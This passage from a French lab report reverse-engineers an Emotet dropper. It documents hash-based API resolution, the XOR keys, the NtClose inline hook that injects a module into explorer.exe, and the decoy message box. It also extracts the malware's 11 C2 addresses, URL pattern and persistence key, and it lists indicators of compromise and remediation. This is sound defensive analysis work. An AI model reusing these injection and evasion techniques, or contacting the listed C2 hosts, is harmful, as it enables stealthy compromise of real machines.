| `.reloc` | 0x400 | 5,49 | table de relocations |

- `strings` ne trouve que 135 chaînes ASCII et aucune chaîne UTF-16. Ce sont pour l'essentiel des fragments d'instructions (`D$dSUV`, `SUVWj`...) et des tables d'octets.
- Aucune des chaînes observées en dynamique n'apparaît en clair : ni les 11 adresses IP, ni le User-Agent `Mozilla/5.0 ...`, ni l'URL `.php`, ni la clé `Run`, ni le texte du leurre Adobe Reader. Seule une chaîne de format `%x%d%d%d` est lisible.

Avec l'absence totale d'imports, ces résultats montrent que la charge est elle-même protégée. Les noms d'API sont résolus à l'exécution (vraisemblablement par empreinte), et la configuration (C2, chaînes) est chiffrée dans `.data`. Pour retrouver ces éléments, il faut analyser le code de `.text` dans Ghidra, à partir du point d'entrée 0x401650.

![Entropie par section et chaînes de payload.bin (Kali/KVM)](figures/kali13_payload_entropy.png)

![Chaînes ASCII et UTF-16 de payload.bin (Kali/KVM)](figures/kali14_payload_strings.png)

**Analyse dans Ghidra.** `payload.bin` a été importé dans Ghidra, puis sa décompilation (`payload_decomp.c`) et son désassemblage (`payload_decomp.txt`) ont été exportés. Ces exports contiennent aussi les octets des données initialisées (`.data`), ce qui a permis de décoder statiquement les chaînes et les tables d'empreintes. Une copie renommée de la décompilation est fournie dans `payload_decomp_renomme.c`.

**Résolution des API par empreinte.** La charge ne contient aucune table d'imports : elle retrouve elle-même ses fonctions Windows.

- `GetModuleByHash` (0x402950) parcourt la liste des modules chargés (`PEB->Ldr`). Pour chaque module, elle calcule une empreinte de son nom en minuscules :

  ```
  h = h * 0x19660d + 0x3c6ef35f + caractère
  ```

  Elle compare ensuite le résultat à la valeur recherchée. Les deux valeurs utilisées au point d'entrée sont `0xA4137E37` = `ntdll.dll` et `0x98853A78` = `kernel32.dll`.
- `ResolveApiByHash` (0x4025b0) parcourt la table d'exports du module, calcule la même empreinte sur chaque nom de fonction, la combine par XOR avec `0x8D51CB92`, et la compare à une table d'empreintes stockée dans `.data`. Elle gère aussi les exports redirigés (`ResolveForwarder`).
- Trois tables sont résolues : 36 fonctions de `ntdll` (table 0x406718), 99 de `kernel32` (table 0x4067a8) et 29 de `advapi32` (table 0x406938, après chargement de la DLL par `LoadAdvapi32`).

En recalculant ces empreintes sur une liste de noms d'exports connus, 145 des 164 fonctions ont été identifiées. Parmi elles : `NtQuerySystemInformation`, `OpenProcess`, `VirtualAllocEx`, `WriteProcessMemory`, `ReadProcessMemory`, `VirtualProtectEx`, `CreateRemoteThread`, `NtCreateThreadEx`, `NtQueueApcThread`, `RtlDecompressBuffer`, `IsWow64Process`, `CreateMutexW`, `RegCreateKeyExW`, `RegSetValueExW`, `RegNotifyChangeKeyValue`, `CryptAcquireContextW`, `CryptGenKey`, `CryptEncrypt`, `CryptExportKey` et `AdjustTokenPrivileges`.

```c
void __cdecl ResolveApiByHash(int param_1,uint param_2,int param_3)
{
  ...
      while (cVar2 != '\0') {
        pcVar7 = pcVar7 + 1;
        uVar9 = uVar9 * 0x19660d + 0x3c6ef35f + (int)cVar2;   // empreinte du nom
        cVar2 = *pcVar7;
      }
      ...
          if (*(uint *)(param_1 + uVar10 * 4) == (uVar9 ^ 0x8d51cb92)) {
            ...                                               // adresse de la fonction
            *(char ***)(param_3 + uVar10 * 4) = ppcVar8;      // rangée dans la table de pointeurs
  ...
}
```

**Chaînes chiffrées.** Les chaînes utiles sont chiffrées par XOR avec une clé de 21 octets (`9eab8d53fe59786924bbf7433b76224c95907ae116`, à 0x40643c) et déchiffrées juste avant usage. Les dix chaînes trouvées, décodées statiquement :

| Adresse | Chaîne déchiffrée | Utilisée par |
|---|---|---|
| 0x406520 | `SeDebugPrivilege` | `MainThread` puis `EnableSeDebugPrivilege` |
| 0x406454 | `advapi32.dll` | `LoadAdvapi32` |
| 0x406460 | `shell32.dll` | `GetLocalAppDataPath` |
| 0x406490 | `SHGetFolderPathW` | `GetLocalAppDataPath` |
| 0x4064ac | `%s\{%08X-%04X-%04X-%04X-%08X%04X}.exe` | `BuildInstallPath` |
| 0x4064d4 | `%s\%X~` | `BuildTempPath` |
| 0x40659c | `Adobe Reader` | `DecoyThread` |
| 0x4065a8 | `Adobe Reader could not open '%s' because it is either not a supported file type or because the file has been damaged (for example, it was sent as an email attachment and wasn't correctly decoded).` | `DecoyThread` |
| 0x406484 | `user32.dll` | `DecoyThread` |
| 0x4064a0 | `MessageBoxW` | `DecoyThread` |

Le modèle `%s\{%08X-%04X-%04X-%04X-%08X%04X}.exe` est exactement celui du fichier de persistance observé en dynamique (`AppData\Local\{47EBD130-D7F3-90AD-6E30-172749A388CE}.exe`, section 4.6).

**Déroulement de la charge.**

1. `entry` (0x401650) : résolution des API de `ntdll` et `kernel32`, chargement de `advapi32`, calcul d'une empreinte propre à la machine (`DeriveRc4Key`), puis lancement de deux threads : `MainThread` (0x4010c0) et `DecoyThread` (0x401220). Le processus attend la fin des deux threads, puis se termine (`ExitProcess`).
2. `DeriveRc4Key` (0x402ae0) : lit le SID de l'utilisateur (`OpenProcessToken`, `GetTokenInformation(TokenUser)`), en calcule une empreinte par décalages et XOR, la met en forme avec `"%x%d%d%d"`, et initialise avec le résultat une clé RC4 (`Rc4Init`, 0x401750 ; chiffrement par `Rc4Crypt`, 0x4018b0). La clé dépend donc de la victime.
3. `MainThread` : déchiffre `SeDebugPrivilege` et active ce privilège (`EnableSeDebugPrivilege` : `OpenThreadToken` ou `OpenProcessToken`, `LookupPrivilegeValueW`, `AdjustTokenPrivileges`), puis appelle `InjectExplorer` et `Install`.
4. `InjectExplorer` (0x401000) : liste les processus (`NtQuerySystemInformation`, classe 5), calcule l'empreinte de chaque nom et cherche `0xB316A779`, qui est l'empreinte de `explorer.exe`. Il ouvre ce processus avec les droits `0x438` (lecture, écriture et opérations mémoire, interrogation), puis appelle `InjectProcess`.
5. `InjectProcess` (0x402370) : choisit la variante 32 bits (`InjectHook32`) ou 64 bits (`InjectHook64`) selon `GetNativeSystemInfo` et `IsWow64Process`. Les fonctions `X64Stub1` à `X64Stub3`, vides dans la décompilation, contiennent vraisemblablement du code 64 bits que Ghidra n'a pas analysé.
6. Préparation du module injecté (`AllocRemote32`/`64`, `PrepareModule`, `DecompressModule`, `MapModule`) : un module embarqué dans `.data` (à partir de 0x4069e8) est décompressé avec `RtlDecompressBuffer` au format LZNT1 (valeur 2). Une zone `PAGE_EXECUTE_READWRITE` est allouée dans `explorer.exe` (`VirtualAllocEx`, 0x3000, 0x40). Le module y est projeté localement : en-têtes, sections (`CopySections`), relocations 32 bits (`ApplyRelocs32`, type 3) ou 64 bits (`ApplyRelocs64`, type 0xA). L'entropie de 7,24 de `.data` correspond à ce module compressé.
7. `InjectHook32` (0x401e60) : pose un **hook en ligne sur `NtClose` dans `explorer.exe`**. La cible est l'adresse de `NtClose`, placée par `MainThread` dans l'en-tête du bloc (`*(g_pModuleBlob + 0x14) = pNtClose`). Le code :
   - lit les 16 premiers octets de `NtClose` (`ReadProcessMemory`) ;
   - les découpe en instructions entières avec un désassembleur de longueur (`Hde32Disasm`, 0x403220 ; `Hde64Disasm` en 64 bits) et corrige les sauts relatifs ;
   - y ajoute un saut de retour (`0xE9`) pour obtenir un « trampoline » ;
   - écrit le module dans `explorer.exe` (`WriteProcessMemory`) ;
   - rend les 5 premiers octets de `NtClose` modifiables (`VirtualProtectEx`, 0x40) et les remplace par un saut `E9` vers le code injecté (`WriteProcessMemory`, 5 octets).

   Au prochain appel de `NtClose` par `explorer.exe`, le module malveillant s'exécute dans ce processus, sans création de thread distant visible.
8. `Install` (0x402ed0) : construit le chemin d'installation à partir de `%LOCALAPPDATA%` (`SHGetFolderPathW` avec `0x801C` = `CSIDL_LOCAL_APPDATA | CSIDL_FLAG_CREATE`) et du modèle `{GUID}.exe`. Il le compare au chemin du programme en cours (`GetModuleFileNameW`, comparaison sans casse `WcsICmp`). S'ils diffèrent, il crée un nom temporaire `%TEMP%\<hex>~` (`GetTempPathW`) et y copie un fichier en le chiffrant en RC4 par blocs de 16 Ko (`CopyFileRc4` : `CreateFileW`, `ReadFile`, `Rc4Crypt`, `WriteFile`).

```c
void InjectExplorer(void)
{
  piVar2 = (int *)GetProcessList();                 // NtQuerySystemInformation(5)
  ...
        iVar3 = (*pGetCurrentProcessId)();
      } while ((iVar5 == iVar3) || (puVar7 == (ushort *)0x0));
  ...
      iVar3 = iVar3 * 0x19660d + 0x3c6ef35f + uVar4; // empreinte du nom (minuscules)
  ...
  } while ((iVar3 != -0x4ce95887 /* 0xB316A779 = hash("explorer.exe") */) ||
           (iVar5 = (*pOpenProcess)(0x438,0,iVar5), iVar5 == 0));
  InjectProcess();
  (*pCloseHandle)(iVar5);
  ...
}
```

```c
void __cdecl InjectHook32(undefined4 param_1)
{
  ...
    iVar4 = *(int *)(g_pModuleBlob + 0x14);                       // adresse de NtClose
    iVar5 = (*pReadProcessMemory)(param_1,iVar4,local_40 + 0x30,0x10);
    ...
        Hde32Disasm((ushort *)(uVar8 + 0x50 + local_40));       // longueur des instructions
    ...
      *(undefined1 *)(bVar2 + 0x50 + local_40) = 0xe9;            // saut de retour du trampoline
    ...
      iVar5 = (*pWriteProcessMemory)(unaff_EBX,iStack_5c,local_40,param_1,0);
      if ((iVar5 != 0) && (iVar5 = (*pVirtualProtectEx)(unaff_EBX,iVar4,5,0x40,auStack_10), iVar5 != 0))
      {
        (*pWriteProcessMemory)(unaff_EBX,iVar4,&uStack_74,5,0);  // JMP E9 écrit sur NtClose
      }
  ...
}
```

**Le second thread : le leurre (`DecoyThread`, 0x401220).** L'adresse de départ du second thread n'avait pas été reconnue comme fonction par Ghidra. Une fois la fonction créée à la main, sa décompilation montre qu'il affiche le faux message d'erreur :

1. il construit le chemin d'installation (`BuildInstallPath`) et le compare au chemin du programme (`GetModuleFileNameW`, `WcsICmp`). Le leurre n'est affiché que si le programme ne tourne pas déjà depuis `%LOCALAPPDATA%\{GUID}.exe`, c'est-à-dire lors de la première exécution, et pas lors des relances par la clé Run ;
2. il déchiffre le titre `Adobe Reader` et le texte du message, qui contient un `%s` ;
3. il extrait du chemin du programme le nom du fichier sans extension (`ocr`), et l'insère dans le message avec `_snwprintf` ;
4. il déchiffre `user32.dll` et `MessageBoxW`, charge la DLL (`LoadLibraryA`) et récupère la fonction (`GetProcAddress`) ;
5. il attend 560 ms (`Sleep(0x230)`), puis affiche la boîte de dialogue avec l'icône d'information (`MB_ICONINFORMATION` = 0x40).

C'est exactement le message de la figure 16 : « Adobe Reader could not open 'ocr' because... », avec l'icône « i ». Le leurre est donc affiché par la charge, dans le second `ocr.exe` (PID 8328), et non par le loader VB6. Cela explique aussi que `user32.dll` figure parmi les DLL chargées par le PID 8328 (figure 20).

```c
undefined4 DecoyThread(void)
{
  bVar2 = BuildInstallPath();                      // %LOCALAPPDATA%\{GUID}.exe
  if (CONCAT31(extraout_var,bVar2) != 0) {
    iVar3 = (*pGetModuleFileNameW)();
    if ((iVar3 != 0) &&
       (iVar3 = WcsICmp((ushort *)((int)register0x00000010 + -0x41c)), iVar3 != 0)) {
      ...                                          // déchiffre "Adobe Reader" (g_enc_AdobeReader)
      ...                                          // déchiffre le message (g_enc_decoyMessage)
      ...                                          // nom du fichier sans extension
      (*p_snwprintf)(iVar5,0x1c8,iVar3,psVar7);    // message avec '%s' = "ocr"
      ...                                          // déchiffre "user32.dll" et "MessageBoxW"
      iVar3 = (*pLoadLibraryA)(pbVar15);
      if ((iVar3 != 0) &&
         (pcVar10 = (code *)(*pGetProcAddress)(iVar3,pbVar9), pcVar10 != (code *)0x0)) {
        (*pSleep)(0x230);                          // 560 ms
        (*pcVar10)(0,iVar5,uVar17,0x40);           // MessageBoxW(NULL, message, "Adobe Reader", MB_ICONINFORMATION)
      }
      ...
}
```

**Ce qui n'est pas dans le code de la charge.** Même avec le second thread, la charge ne résout aucune fonction réseau (ni `ws2_32`, ni `wininet`) et ne contient ni les 11 adresses IP, ni le User-Agent, ni l'URL `.php`, ni la clé `Run`. Les fonctions de registre (`RegCreateKeyExW`, `RegSetValueExW`, `RegNotifyChangeKeyValue`) et de chiffrement (`CryptGenKey`, `CryptEncrypt`, `CryptExportKey`) sont résolues, mais aucun appel n'y apparaît dans les fonctions décompilées.

Ces comportements appartiennent donc au module compressé injecté dans `explorer.exe`, ce que confirme son extraction (section 6.4). Deux observations dynamiques vont dans ce sens : les connexions vers les C2 se répètent pendant plusieurs minutes alors que les deux `ocr.exe` se sont terminés (section 4.4), et la clé Run n'apparaît pas dans le cliché Regshot (section 4.6), ce qui suggère une écriture plus tardive, par un autre processus. Le chargement de `ws2_32.dll` par le PID 8328 (figure 20) reste à expliquer. Il peut venir d'une dépendance des DLL chargées par la charge (`shell32`, `user32`) ; cela n'a pas été vérifié.

**Suite.** Le module embarqué est extrait et examiné en section 6.4.

### 6.4 Module injecté dans explorer.exe

**Extraction.** Le script `decompresse_module.py`, exécuté dans la VM d'analyse sur `payload.bin`, reproduit sans rien exécuter ce que fait la charge avant l'injection (`PrepareModule`, `DecompressModule`, section 6.3) :

1. il lit le bloc `g_moduleBlob` (0x4069e8). Ce bloc commence par deux tailles (14 040 et 17 698 octets) et un en-tête de 0x70 octets, puis contient deux parties ;
2. chaque partie commence par sa taille décompressée (4 octets), puis 4 octets nuls, puis les données compressées au format LZNT1 ;
3. il décompresse chaque partie, comme `RtlDecompressBuffer` : on obtient exactement les tailles attendues (20 480 et 25 088 octets) ;
4. il restaure les en-têtes PE, effacés dans les deux modules : signatures `MZ` et `PE`, champ `Machine`, `Magic`, date et noms de sections sont à zéro, seuls les champs nécessaires au chargement manuel (`e_lfanew`, tailles, table des sections, relocations, exports) sont conservés. Cet effacement empêche de repérer le module par ses signatures, sur le disque comme en mémoire ;
5. il déchiffre les chaînes avec la clé XOR de 21 octets de la charge, et recherche les 11 adresses IP C2 observées en dynamique.

| Module | Taille | Sections | MD5 | SHA-256 |
|---|---|---|---|---|
| `module_32.bin` (32 bits) | 20 480 | 4 | `e03a69442ce17af29c7698e74b9e8cc2` | `cf95d3d7b2c6487e2b3fecd1550ef1f76695d4e01c3f536e27afe1df75d4876a` |
| `module_64.bin` (64 bits) | 25 088 | 5 | `b5b9954b76a2fabb1b7857d1ba1f5885` | `930fd9ad8ba4ad73c6159a8e29269c34b6c9d91575a7862e002d697c545b68eb` |

Les empreintes portent sur les modules après restauration des en-têtes. La charge choisit l'un ou l'autre selon l'architecture de `explorer.exe` (`InjectHook32` ou `InjectHook64`, section 6.3).

**Configuration en clair, une fois déchiffrée.** Les deux modules contiennent les mêmes chaînes chiffrées (le script peut afficher un caractère parasite après la fin réelle d'une chaîne ; ils sont retirés ci-dessous) :

| Chaîne déchiffrée | Interprétation |
|---|---|
| `advapi32.dll`, `shell32.dll`, `user32.dll`, `SHGetFolderPathW` | registre, dossiers utilisateur, interface |
| `wininet.dll` | communication HTTP par l'API WinInet |
| `crypt32.dll` | fonctions cryptographiques (chiffrement des échanges avec le C2, hypothèse) |
| `http://%u.%u.%u.%u:%u/%x/%d.php` | modèle d'URL du C2 : adresse IP, port, un nombre hexadécimal et un nombre décimal, exactement la forme `http://<IP>:8080/2ded89d6/-1635228531.php` observée (section 4.7) |
| `Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 7.1; Trident/5.0)` | le User-Agent factice observé (figure 27) |
| `Software\Microsoft\Windows\CurrentVersion\Run` | la clé de persistance observée (figure 23) |
| `%s\{%08X-%04X-%04X-%04X-%08X%04X}.exe` | nom de la copie dans `%LOCALAPPDATA%` |
| `Identities\{%08X-%04X-%04X-%04X-%08X%04X}\%s` | sous-clé de registre propre au malware, vraisemblablement sous `HKCU\Identities`, pour y stocker des données (configuration, modules) ; non observée en dynamique |
| `%s\%X.bat` | nom de fichier batch, vraisemblablement pour supprimer l'exécutable d'origine après installation ; non observé |
| `%s\%X~` | fichier temporaire, déjà vu dans la charge (`CopyFileRc4`) |
| `Zone.Identifier` | flux alternatif NTFS qui marque un fichier comme téléchargé depuis Internet ; sa suppression évite les avertissements de Windows (hypothèse) |
| `S:(ML;;NW;;;LW)D:(A;;RPWPFAKAGA;;;WD)(A;;RPWPFAKAGA;;;AC)` et `S:(ML;;NW;;;LW)` | descripteurs de sécurité SDDL avec étiquette d'intégrité faible : ils rendent un objet accessible à des processus à faible intégrité, comme un navigateur en mode protégé (hypothèse sur l'usage) |
| `SeDebugPrivilege`, `%x%d%d%d`, `%s_%s_%x%x`, `%s:%s` | privilège de débogage, mises en forme d'identifiants (hypothèse : identifiant du poste infecté envoyé au C2) |
| `Adobe Reader` et le texte du leurre | même leurre que dans la charge (section 6.3) |

**Liste des C2.** Les 11 adresses IP C2 sont stockées en binaire, sous forme de mots de 32 bits consécutifs (à 0x4360 dans le module 32 bits, à 0x5598 dans le module 64 bits), suivies de la valeur 11, le nombre d'entrées. Leur ordre est exactement celui des tentatives de connexion de la capture réseau (figure 25) :

| # | Adresse | Mot de 32 bits |
|---|---|---|
| 1 | 119.59.124.163 | `0x773B7CA3` |
| 2 | 192.163.239.60 | `0xC0A3EF3C` |
| 3 | 188.126.72.179 | `0xBC7E48B3` |
| 4 | 200.159.128.132 | `0xC89F8084` |
| 5 | 195.219.57.34 | `0xC3DB3922` |
| 6 | 64.207.134.54 | `0x40CF8636` |
| 7 | 103.245.153.70 | `0x67F59946` |
| 8 | 202.44.54.4 | `0xCA2C3604` |
| 9 | 178.23.244.51 | `0xB217F433` |
| 10 | 103.228.200.37 | `0x67E4C825` |
| 11 | 162.144.46.185 | `0xA2902EB9` |

Stockées en binaire, dans un module compressé lui-même caché dans une charge chiffrée, ces adresses étaient invisibles à toutes les analyses précédentes : on ne les connaissait que par la capture réseau et par VirusTotal. Le reverse engineering les retrouve directement dans le code du malware, ce qui prouve qu'elles sont codées en dur, et permet de les extraire sans exécuter l'échantillon.

**Conclusion sur le module.** Ce module est le cœur d'Emotet : il porte la configuration (liste des C2, modèle d'URL, User-Agent), la persistance (clé Run, nom de la copie) et les fonctions de communication (WinInet, chiffrement). Il est injecté dans `explorer.exe` par la charge, ce qui explique que les connexions vers les C2 se poursuivent après la fin des deux `ocr.exe` (section 4.4), et que la clé Run apparaisse après le second cliché Regshot (section 4.6). L'analyse de son code (protocole C2, chiffrement des requêtes, fonctions bancaires) dépasse le cadre de ce TP.

![Sortie de decompresse_module.py : module 32 bits, chaînes déchiffrées (Kali/KVM)](figures/kali15_module32_strings.png)

![Sortie de decompresse_module.py : liste des 11 C2 et module 64 bits (Kali/KVM)](figures/kali16_module_c2_list.png)

![Sortie de decompresse_module.py : chaînes et C2 du module 64 bits (Kali/KVM)](figures/kali17_module64_strings.png)

### 6.5 Synthèse du fonctionnement

```
ocr.exe (loader VB6)
 │
 ├─ entry ─► ThunRTMain ─► Form_Load (FUN_00406e00) ─► Main (FUN_004063c0)
 │
 ├─ 1. GetOwnPath : shellcode 27 octets via CallWindowProcA ─► PEB->ImagePathName
 ├─ 2. Open/Get/Close : lecture de son propre fichier (96 535 octets)
 ├─ 3. SplitStr(buf, "5665778782565768827838") ─► parts(1) = bloc de l'overlay
 ├─ 4. DecryptStr / XorBytes(parts(1), "57576736879580478257258376974939")
 │        clair[i] = c[i] ^ cle[i%32] ^ (0xFF - i%256)  ─► exécutable PE (VS2008)
 └─ 5. RunPE : shellcode 970 octets via CallWindowProcA
          ├─ auto-déchiffrement XOR 0x40A5015C
          ├─ résolution des API via le DllFunctionCall de MSVBVM60
          └─ process hollowing :
               CreateProcessW(ocr.exe, CREATE_SUSPENDED) ─► NtUnmapViewOfSection
               ─► NtAllocateVirtualMemory (RWX) ─► NtWriteVirtualMemory (en-têtes + sections)
               ─► NtGetContextThread / NtSetContextThread (EAX = point d'entrée)
               ─► NtResumeThread
                      │
                      ▼
          2e ocr.exe = payload.bin (C, VS2008, sans imports)
           ├─ API résolues par empreinte (ntdll, kernel32, advapi32), chaînes XOR (clé 21 octets)
           ├─ clé RC4 dérivée du SID de l'utilisateur
           ├─ DecoyThread : MessageBoxW "Adobe Reader could not open 'ocr'..." (1re exécution)
           ├─ SeDebugPrivilege
           ├─ InjectExplorer : recherche hash("explorer.exe") = 0xB316A779, OpenProcess(0x438)
           │     └─ module LZNT1 décompressé ─► VirtualAllocEx (RWX) ─► WriteProcessMemory
           │        ─► hook en ligne de NtClose (JMP E9) dans explorer.exe
           └─ Install : %LOCALAPPDATA%\{GUID}.exe, copie chiffrée RC4 via %TEMP%\<hex>~
                      │
                      ▼
          module injecté dans explorer.exe (cœur d'Emotet, section 6.4) :
           ├─ 11 C2 en binaire (0x773B7CA3 = 119.59.124.163, ...) ; port 8080 observé en dynamique
           ├─ http://%u.%u.%u.%u:%u/%x/%d.php, User-Agent "Windows NT 7.1", WinInet
           └─ clé Run, sous-clé Identities\{GUID}, %X.bat, Zone.Identifier
```

**Ce que le reverse engineering apporte par rapport aux analyses statique et dynamique :**

- le rôle exact des 10 fonctions du loader, et l'absence de toute fonction de persistance, de réseau ou de téléchargement dans le loader : ces comportements, observés en dynamique, appartiennent à la charge et au module injecté ;
- l'algorithme de déchiffrement de l'overlay, désormais établi par le code, avec la clé et le délimiteur ;
- trois shellcodes exécutés via `CallWindowProcA`, dont un second niveau chiffré (XOR `0x40A5015C`) qui n'apparaissait dans aucune analyse précédente ;
- la technique d'injection : process hollowing de sa propre copie, ce qui explique le second `ocr.exe` observé en dynamique ;
- la méthode de résolution des API, qui réutilise `DllFunctionCall` sans passer par `GetProcAddress` ni par le PEB ;
- la correction des détections d'anti-débogage de capa, très probablement des faux positifs ;
- l'absence de `MsgBox` dans le loader : le faux message Adobe Reader est affiché par le second thread de la charge (`DecoyThread`, section 6.3), uniquement à la première exécution ;
- dans la charge déchiffrée : la résolution des API par empreinte, les chaînes chiffrées (dont le modèle de nom `{GUID}.exe` de la persistance), l'élévation `SeDebugPrivilege`, et la preuve de l'injection dans `explorer.exe` par hook de `NtClose`, que l'analyse dynamique n'avait pas pu établir ;
- dans le module injecté : la configuration complète (11 C2 en binaire dans l'ordre de la capture, modèle d'URL, User-Agent, clé Run) et des éléments non observés en dynamique (sous-clé `Identities\{GUID}`, fichier `.bat`, `Zone.Identifier`).

---

## 7. Indicateurs de compromission (IoCs)

La source indique l'étape qui a produit l'indicateur : Statique, Dynamique, Reverse, ou VirusTotal (non encore vérifié par nos soins).

| Type | Valeur | Source |
|---|---|---|
| Hash MD5 | `8baa9b809b591a11af423824f4d9726a` | Statique |
| Hash SHA-1 | `29d6161522c7f7f21b35401907c702bddb05ed47` | Statique |
| Hash SHA-256 | `6393fe8dd4721190f240e22feeb769675b6194a70cabd5a415c2364686a9089c` | Statique |
| ssdeep | `1536:8gVgsgm8VUWq8qt3jhOrpOlVPac2xK2uypKG4lvhGnyVUEom2OEKI:/avzbqTOrpOyc2xKZbcnyVUEof7KI` | Statique |
| Nom de fichier | `ocr.bin` | Statique |
| MD5 overlay | `01be9975fd7234e033d378c5ca035bd2` | Statique |
| SHA-256 overlay | `25d8ec7b535ce47ce8adf6d8d0e962be9d6f518a82d5b971124506984a1aecb5` | Statique |
| Délimiteur de l'overlay | `5665778782565768827838` | Statique |
| Clé de déchiffrement | `57576736879580478257258376974939` | Statique |
| Chaîne | `NOFAstb.exe` | Statique |
| Clé XOR du shellcode RunPE | `0x40A5015C` | Reverse |
| Technique | process hollowing de sa propre copie (`CreateProcessW` suspendu, `NtUnmapViewOfSection`, `NtWriteVirtualMemory`, `NtSetContextThread`, `NtResumeThread`) | Reverse |
| Technique | exécution de shellcode via `CallWindowProcA` | Reverse |
| MD5 charge déchiffrée (`payload.bin`) | `3fbf0b0ccefbc7421aadf5f439e34882` | Reverse |
| SHA-256 charge déchiffrée | `d746baede2c747ba668d4a0e628d8af02850839e55986e7603330d273ae6cc98` | Reverse |
| Modèle de nom de fichier | `%LOCALAPPDATA%\{%08X-%04X-%04X-%04X-%08X%04X}.exe` | Reverse |
| Fichier temporaire | `%TEMP%\<hexadécimal>~` | Reverse |
| Technique | hook en ligne de `NtClose` dans `explorer.exe` (injection de module) | Reverse |
| Technique | résolution d'API par empreinte (`h*0x19660d + 0x3c6ef35f + c`, XOR `0x8D51CB92`) | Reverse |
| Clé XOR des chaînes de la charge | `9eab8d53fe59786924bbf7433b76224c95907ae116` | Reverse |
| Privilège demandé | `SeDebugPrivilege` | Reverse |
| MD5 module injecté 32 bits | `e03a69442ce17af29c7698e74b9e8cc2` (en-têtes restaurés) | Reverse |
| SHA-256 module injecté 32 bits | `cf95d3d7b2c6487e2b3fecd1550ef1f76695d4e01c3f536e27afe1df75d4876a` | Reverse |
| MD5 module injecté 64 bits | `b5b9954b76a2fabb1b7857d1ba1f5885` (en-têtes restaurés) | Reverse |
| SHA-256 module injecté 64 bits | `930fd9ad8ba4ad73c6159a8e29269c34b6c9d91575a7862e002d697c545b68eb` | Reverse |
| Modèle d'URL C2 | `http://%u.%u.%u.%u:%u/%x/%d.php` | Reverse |
| Registre | `HKCU\Identities\{%08X-%04X-%04X-%04X-%08X%04X}\%s` (emplacement exact à confirmer) | Reverse |
| Fichier | `%s\%X.bat` | Reverse |
| Bibliothèques | `wininet.dll`, `crypt32.dll` chargées par le module | Reverse |
| Texte du leurre | `Adobe Reader could not open '%s' because it is either not a supported file type or because the file has been damaged (...)` (`MessageBoxW`, titre `Adobe Reader`) | Reverse |
| Imphash | `2577f052411e1fa2ad745743e50cc2fa` | VirusTotal |
| IP C2 (port 8080) | 119.59.124.163, 192.163.239.60, 188.126.72.179, 200.159.128.132, 195.219.57.34, 64.207.134.54, 103.245.153.70, 202.44.54.4, 178.23.244.51, 103.228.200.37, 162.144.46.185 | Dynamique, Reverse |
| URL C2 | `http://<IP>:8080/2ded89d6/-1635228531.php` (modèle `/<hex>/<décimal>.php`) | Dynamique |
| User-Agent | `Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 7.1; Trident/5.0)` | Dynamique |
| Persistance | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, valeur `{47EBD130-D7F3-90AD-6E30-172749A388CE}` | Dynamique |
| Chemin de fichier | `%LOCALAPPDATA%\{47EBD130-D7F3-90AD-6E30-172749A388CE}.exe` (copie de l'échantillon) | Dynamique |
| Fenêtre leurre | faux message d'erreur « Adobe Reader » | Dynamique |
| Mutex | `C:?PXNR?REBQ.EXE`, `C:?XNDFDL?FBOS.EXE` | VirusTotal |
| Injection | `explorer.exe` (hook de `NtClose`) | VirusTotal, Reverse |

## 8. Conclusion

L'échantillon `ocr.bin` est un dropper de la famille **Emotet** (version de 2015), organisé en trois étages emboîtés, chacun protégé :

1. **Le loader VB6** (`ocr.bin`, 96 535 octets). C'est un programme Visual Basic 6 sans fonction malveillante visible : il relit son propre fichier, isole l'overlay entre deux délimiteurs, le déchiffre par XOR avec une clé de 32 chiffres, puis exécute le résultat par process hollowing d'une copie de lui-même. Il passe pour cela par des shellcodes lancés via `CallWindowProcA`, dont l'un est lui-même chiffré.
2. **La charge** (`payload.bin`, 50 176 octets, C, sans imports). Elle résout ses API par empreinte, chiffre ses chaînes, affiche le leurre Adobe Reader à la première exécution, active `SeDebugPrivilege`, prépare la copie dans `%LOCALAPPDATA%\{GUID}.exe`, et injecte un module dans `explorer.exe` en détournant `NtClose`.
3. **Le module injecté** (versions 32 et 64 bits, compressées en LZNT1, en-têtes effacés). C'est le cœur d'Emotet : il porte la liste des 11 C2, le modèle d'URL `http://%u.%u.%u.%u:%u/%x/%d.php`, le User-Agent et la clé de persistance `Run`, et communique en HTTP via WinInet.

**Recoupement des analyses.** Chaque étape a vérifié les hypothèses de la précédente :

- l'analyse statique a révélé un loader VB6 portant un overlay chiffré, une clé et un délimiteur ;
- l'analyse dynamique a observé le leurre, la relance de soi-même, la lecture de l'overlay, la persistance par la clé Run et les connexions vers 11 C2 sur le port 8080 ;
- le reverse engineering a expliqué chacun de ces comportements par le code : déchiffrement de l'overlay, process hollowing (image de 0x10000 octets sans VB6, comme observé pour le PID 8328), leurre affiché par le second thread de la charge, injection dans `explorer.exe` par hook de `NtClose`, et extraction de la configuration (11 C2 dans l'ordre de la capture, User-Agent, URL, clé Run).

Il a aussi apporté des éléments invisibles autrement : la clé XOR de 32 chiffres et la formule de déchiffrement, la clé `0x40A5015C` du shellcode, la méthode de résolution des API, la clé XOR des chaînes de la charge et du module, la sous-clé `Identities\{GUID}`, le fichier `.bat` et la suppression probable de `Zone.Identifier`. Il a enfin corrigé une conclusion de l'analyse statique : la détection de débogueur signalée par capa est très probablement un faux positif.

**Limites.** Le module injecté n'a été examiné que par ses chaînes et sa configuration : son code (protocole C2, chiffrement des requêtes, fonctions bancaires) n'a pas été analysé, et ces fonctions n'ont pas pu être observées faute de réponse d'un vrai C2. Plusieurs interprétations restent des hypothèses, signalées comme telles : usage du fichier `.bat`, de la sous-clé `Identities`, des descripteurs SDDL, et origine du chargement de `ws2_32.dll` par le PID 8328. Le chemin complet de la clé `bam` reste à relever.

**Détection et remédiation.** Les indicateurs de la section 7 permettent de détecter l'infection : empreintes des trois étages, valeur `{GUID}` sous `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` avec un exécutable de même nom dans `%LOCALAPPDATA%`, requêtes POST vers `/<hex>/<décimal>.php` sur le port 8080 avec le User-Agent « Windows NT 7.1 », et les 11 adresses C2. La remédiation consiste à isoler le poste, supprimer la valeur Run et la copie `{GUID}.exe`, redémarrer pour éliminer le module injecté dans `explorer.exe`, vérifier la sous-clé `HKCU\Identities\{GUID}`, et bloquer les adresses C2. Le leurre visant à faire ouvrir une fausse facture, la sensibilisation des utilisateurs aux pièces jointes reste la première protection.
